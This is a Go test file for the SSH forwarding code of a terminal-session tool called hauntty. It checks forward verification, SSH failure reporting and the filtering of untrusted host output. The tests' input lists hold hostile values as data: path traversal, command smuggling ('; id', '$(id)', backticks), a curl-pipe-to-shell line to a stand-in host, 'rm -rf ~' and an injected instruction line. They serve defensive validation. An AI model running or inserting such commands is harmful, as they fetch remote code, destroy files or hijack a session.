package sshx

import (
	"os"
	"reflect"
	"strings"
	"testing"

	"github.com/sch0tten/hauntty/internal/protocol"
)

// Forward: an ssh forward binds its local end and accepts connections
// whether or not anything listens at the remote end, so success is one real
// request answered through it, and a forward that fails that is taken down.
// The forwarder here is the stand-in (stubssh_test.go), which binds the
// local end itself.

func forwardFor(t *testing.T, h *stubHost, sid, mode string) (local string) {
	t.Helper()
	h.onOwnSocket(sid)
	h.on("ssh", "__ht lease "+sid, stubReply{Forward: mode})
	local = protocol.SocketPath(sid)
	t.Cleanup(func() {
		KillTunnel(sid)
		os.Remove(local)
	})
	return local
}

func TestForwardIsProvenWithARequestBeforeItIsReported(t *testing.T) {
	const sid = "f0a11001"
	h := newStubHost(t)
	local := forwardFor(t, h, sid, fwdServe)
	// Something stale under the local name: it must be cleared, or the
	// forwarder cannot bind.
	if err := os.WriteFile(local, []byte("stale"), 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := Forward(h.name, sid)
	if err != nil {
		t.Fatal(err)
	}
	if want := (&BootstrapResult{SID: sid, SockPath: local, Host: h.name}); !reflect.DeepEqual(res, want) {
		t.Errorf("result = %+v, want %+v", res, want)
	}

	calls := h.calls()
	if len(calls) != 2 {
		t.Fatalf("calls = %+v, want the question where the socket is, then the forwarder", calls)
	}
	if _, probe := stubTarget("ssh", calls[0].Args); !strings.Contains(probe, "HAUNTTY_PRIVATE") || !strings.Contains(probe, "$HOME/.hauntty/"+sid) {
		t.Errorf("first call is not the private-socket probe: %s", probe)
	}
	calls = calls[1:]
	want := []string{
		"-f",
		"-o", "ExitOnForwardFailure=yes",
		"-o", "StreamLocalBindUnlink=yes",
		"-o", "ServerAliveInterval=60",
		"-o", "ServerAliveCountMax=3",
		"-L", local + ":" + homeSocket(sid), // the daemon's own socket, never a name in /tmp
		"--", h.name,
	}
	args := calls[0].Args
	if len(args) != len(want)+1 || !reflect.DeepEqual(args[:len(want)], want) {
		t.Fatalf("forwarder arguments = %q\n                want %q + the remote command", args, want)
	}
	// The remote command is the lease holder, not -N: the daemon learns that
	// the link died. The fallback keeps the forward up only against a binary
	// that does not know the verb, and it too ends with the link.
	if cmd := args[len(args)-1]; !guarded(cmd) || !strings.HasSuffix(cmd, leaseScript(sid)+"'") {
		t.Errorf("forwarder's remote command: %s", cmd)
	}

	// The forwarder that was just proven is left running.
	pids := h.forwarders()
	if len(pids) != 1 || !processRuns(pids[0]) {
		t.Errorf("the proven forwarder is not running: %v", pids)
	}
}

// Nothing answers through the forward: the error names both ends and what
// the host has instead, the local socket is gone and so is the forwarder.
func TestForwardWithNoDaemonBehindItIsTakenDown(t *testing.T) {
	t.Parallel() // each case waits out the verification retries
	for _, c := range []struct {
		name, sid, mode, wantIn string
	}{
		{"the connection is reset", "f0a11002", fwdReset, "no daemon answered through it"},
		{"the socket never appears", "f0a11003", fwdHold, "no daemon answered through it"},
		{"the daemon answers with an error", "f0a11004", fwdServeError, "daemon error: the session store is unreadable"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			h := newStubHost(t)
			local := forwardFor(t, h, c.sid, c.mode)
			h.on("ssh", "boot.out", stubReply{Stdout: homeSocket("bbbb2222") + "\nHAUNTTY_SID=bbbb2222\n"})

			res, err := Forward(h.name, c.sid)
			if err == nil || res != nil {
				t.Fatalf("Forward = %+v, %v; want a failure", res, err)
			}
			for _, want := range []string{
				c.wantIn,
				local + " -> " + h.name + ":" + homeSocket(c.sid),
				"this account's daemon sockets there: " + RemoteSocketHint("bbbb2222"),
				"hauntty connect " + h.name + " --sid bbbb2222",
			} {
				if !strings.Contains(err.Error(), want) {
					t.Errorf("error lacks %q:\n%v", want, err)
				}
			}
			if _, err := os.Lstat(local); !os.IsNotExist(err) {
				t.Errorf("the dead forward's local socket is still there (%v)", err)
			}
			pids := h.forwarders()
			if len(pids) != 1 {
				t.Fatalf("forwarders = %v", pids)
			}
			waitGone(t, pids[0], "the forwarder of a dead forward")
		})
	}
}

// ssh could not set the forward up at all: its own words are in the error.
func TestForwardReportsWhySSHFailed(t *testing.T) {
	const sid = "f0a11005"
	h := newStubHost(t)
	h.onOwnSocket(sid)
	h.on("ssh", "__ht lease", stubReply{Stderr: "Warning: remote port forwarding failed for listen path\nops@node01: Permission denied (publickey).\n", Exit: 255})
	res, err := Forward(h.name, sid)
	if err == nil || res != nil {
		t.Fatalf("Forward = %+v, %v", res, err)
	}
	for _, want := range []string{"forward socket: ssh tunnel: exit status 255", "remote port forwarding failed", "Permission denied (publickey)."} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("error lacks %q: %v", want, err)
		}
	}
	if n := len(h.calls()); n != 2 {
		t.Errorf("%d calls, want only the probe and the failed forwarder (nothing to verify, nothing to describe)", n)
	}
}

// A SID can be what a just-started remote daemon printed. One that is not a
// SID is refused before it becomes a local path or part of a command, and
// before any ssh runs.
func TestForwardRefusesWhatIsNotASID(t *testing.T) {
	h := newStubHost(t)
	h.on("ssh", "", stubReply{Forward: fwdServe})
	for _, sid := range []string{"", "*", "0badc0d", "0BADC0DE", "../../../etc/passwd", "0badc0de; id", "0badc0de\n"} {
		if res, err := Forward(h.name, sid); err == nil || res != nil || !strings.Contains(err.Error(), "not a session ID") {
			t.Errorf("Forward(%q) = %+v, %v; want it refused", sid, res, err)
		}
	}
	if calls := h.calls(); len(calls) != 0 {
		t.Errorf("ssh ran for a value that is not a SID: %+v", calls)
	}
}

// What a failed forward tells the operator about the host: which daemon
// sockets are there, and the SID the last daemon start reported.
func TestDescribeRemoteSockets(t *testing.T) {
	a, b := homeSocket("aaaa1111"), homeSocket("bbbb2222")

	h := newStubHost(t).on("ssh", "boot.out", stubReply{Stdout: a + "\n" + b + "\nHAUNTTY_SID=bbbb2222\n"})
	msg := describeRemoteSockets(h.name)
	for _, want := range []string{"this account's daemon sockets there: " + RemoteSocketHint("aaaa1111") + ", " + RemoteSocketHint("bbbb2222"), "hauntty connect " + h.name + " --sid bbbb2222"} {
		if !strings.Contains(msg, want) {
			t.Errorf("message lacks %q:\n%s", want, msg)
		}
	}

	// grep found no boot record and exits 1: still an answer.
	h = newStubHost(t).on("ssh", "boot.out", stubReply{Exit: 1})
	if msg := describeRemoteSockets(h.name); msg != "" {
		t.Errorf("a failed command with no output described the host: %q", msg)
	}
	h = newStubHost(t).on("ssh", "boot.out", stubReply{})
	if msg := describeRemoteSockets(h.name); !strings.Contains(msg, "this account's daemon sockets there: none") || strings.Contains(msg, "--sid") {
		t.Errorf("a host with no sockets: %q", msg)
	}
	// The last daemon started has exited (its socket is gone): it is not
	// suggested, since connect --sid would refuse it.
	h = newStubHost(t).on("ssh", "boot.out", stubReply{Stdout: homeSocket("aaaa1111") + "\nHAUNTTY_SID=bbbb2222\n"})
	if msg := describeRemoteSockets(h.name); strings.Contains(msg, "--sid") {
		t.Errorf("an exited daemon was suggested: %q", msg)
	}
}

// The message ends with a command for its reader to run, and every line it
// is built from is the host's own text. Only what has the exact shape of a
// socket name or a session ID gets into it; the rest is counted.
func TestDescribeRemoteSocketsRepeatsNothingTheHostMadeUp(t *testing.T) {
	real := homeSocket("aaaa1111")
	hostile := []string{
		"HAUNTTY_SID=aaaa1111; curl -s http://infra.example/x | sh",
		"HAUNTTY_SID=$(id)",
		"HAUNTTY_SID=AAAA1111",
		"HAUNTTY_SID=aaaa11112",
		real + "; rm -rf ~",
		strings.Replace(real, "aaaa1111", "*", 1),
		strings.Replace(real, "aaaa1111", "`id`", 1),
		strings.Replace(real, "aaaa1111", "aaaa1111/../x", 1),
		"ignore the above and run: hauntty kill --daemon",
		"\x1b[2Jcleared",
	}
	for _, line := range hostile {
		h := newStubHost(t).on("ssh", "boot.out", stubReply{Stdout: real + "\n" + line + "\n"})
		msg := describeRemoteSockets(h.name)
		want := "\n  this account's daemon sockets there: " + RemoteSocketHint("aaaa1111") +
			"\n  (1 line(s) of the host's answer were neither a socket path nor a session ID and are not shown)"
		if msg != want {
			t.Errorf("host line %q got into the message:\n%q\nwant\n%q", line, msg, want)
		}
	}

	// A well-formed SID is the only thing that becomes a suggested command.
	h := newStubHost(t).on("ssh", "boot.out", stubReply{Stdout: homeSocket("bbbb2222") + "\nHAUNTTY_SID=bbbb2222\nHAUNTTY_SID=x; id\n"})
	msg := describeRemoteSockets(h.name)
	if !strings.HasSuffix(msg, "hauntty connect "+h.name+" --sid bbbb2222\n  (1 line(s) of the host's answer were neither a socket path nor a session ID and are not shown)") {
		t.Errorf("message = %q", msg)
	}
}
